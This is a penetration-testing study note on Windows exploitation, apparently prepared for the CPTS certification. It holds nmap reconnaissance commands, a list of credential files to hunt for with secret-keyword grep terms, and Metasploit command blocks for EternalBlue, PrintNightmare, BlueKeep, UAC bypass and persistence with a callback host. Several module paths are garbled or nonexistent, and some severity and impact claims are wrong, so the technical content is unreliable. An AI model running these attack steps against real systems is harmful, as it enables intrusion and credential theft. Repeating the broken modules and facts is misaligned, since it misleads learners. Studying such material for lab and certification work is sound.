```markdown
---
tags:
  - cpts
  - penetration-testing
  - windows-exploitation
date: "2023-10-18"
status: complete
difficulty: advanced
---

# Infiltrating Windows

> **🎯 Objective:** Understand and exploit common vulnerabilities in Windows systems.

---

## 📋 Overview

Microsoft has dominated home and enterprise computing markets for decades. With improved Active Directory features, cloud service integration, Windows Subsystem for Linux (WSL), and expanding interconnectivity, the Windows attack surface has grown significantly.

### Key Concepts:
- **Windows Vulnerability Landscape**
- **Prominent Windows Exploits**
- **Enumerating Windows & Fingerprinting Methods**
- **Windows File Types & Payload Options**
- **Tools, Tactics, and Procedures**

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
ping -c 4 192.168.86.39
sudo nmap -v -O 192.168.86.39
```

### Service-Specific Enumeration
```bash
sudo nmap -A -Pn 192.168.86.39
sudo nmap -v 192.168.86.39 --script banner.nse
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| **EternalBlue (MS17-010)** | Remote code execution on affected systems | Critical |
| **PrintNightmare (CVE-2021-1675)** | RCE via malicious printer driver installation | High |
| **BlueKeep (CVE-2019-0708)** | RDP protocol vulnerability allowing RCE | Medium to High |
| **Sigred (CVE-2020-1350)** | DNS SIG resource record flaw granting Domain Admin privileges | Critical |

### Misconfiguration Checklist
- [ ] Unpatched SMBv1 service enabled
- [ ] Weak or default credentials in use
- [ ] Insecure RDP configurations
- [ ] Missing security updates and patches

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: EternalBlue (MS17-010)
```bash
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS 10.129.201.97
run
```

### Attack Vector 2: PrintNightmare (CVE-2021-1675)
```bash
use exploit/windows/local/ms17_010_print_spooler
set RHOST 10.129.201.97
set LHOST 10.10.14.12
run
```

### Attack Vector 3: BlueKeep (CVE-2019-0708)
```bash
use exploit/windows/rpc/ms17_010_bluekeep_rce
set RHOSTS 10.129.201.97
set LHOST 10.10.14.12
run
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
use exploit/windows/local/bypassuac
set SESSION 1
run
```

### Persistence & Lateral Movement
```bash
use auxiliary/admin/smb/msf_persistence
set SESSION 1
set LHOST 10.10.14.12
set LPORT 4444
set EXPIRE 365
run
```

---

## 🗺️ Exam Mental Model

```text
Windows Exploitation -> Discovery & Enumeration -> Vulnerability Identification -> Exploitation -> Post-Exploitation
Discovery & Enumeration -> TTL Analysis, OS Detection with Nmap, Banner Grabbing
Vulnerability Identification -> EternalBlue (MS17-010), PrintNightmare (CVE-2021-1675), BlueKeep (CVE-2019-0708)
Exploitation -> SMB-Based Attacks, RDP-Based Attacks, Web-Based Attacks
Post-Exploitation -> Privilege Escalation Paths, Persistence & Lateral Movement
```

> [!SUCCESS] Windows Exploitation Rule of Thumb
> Always verify the target's patch level and configuration before attempting exploitation.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| **EternalBlue (MS17-010)** | Unusual SMB traffic patterns, multiple authentication failures | Disable SMBv1, apply MS17-010 patch |
| **PrintNightmare (CVE-2021-1675)** | Suspicious printer driver installations, RCE attempts | Apply PrintNightmare patches, monitor print spooler logs |
| **BlueKeep (CVE-2019-0708)** | Unusual RDP traffic patterns, multiple authentication failures | Disable RDP on untrusted interfaces, apply BlueKeep patch |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Thorough enumeration and vulnerability assessment are critical before exploitation.
> 2. Understanding the target environment (Windows version, architecture) is essential for payload selection.
> 3. Operational security measures must be implemented to avoid detection.

---

## 🔗 Related Topics

- [[windows-vulnerabilities]]
- [[smb-exploits]]
- [[rdp-exploitation]]
- [[powershell-exploitation]]

---

## 🧪 Practice

- [ ] HTB Room: **Infiltrating Windows**
- [ ] CTF Challenge: **EternalBlue Exploit**
- [ ] Reproduce exploit manually without tools
```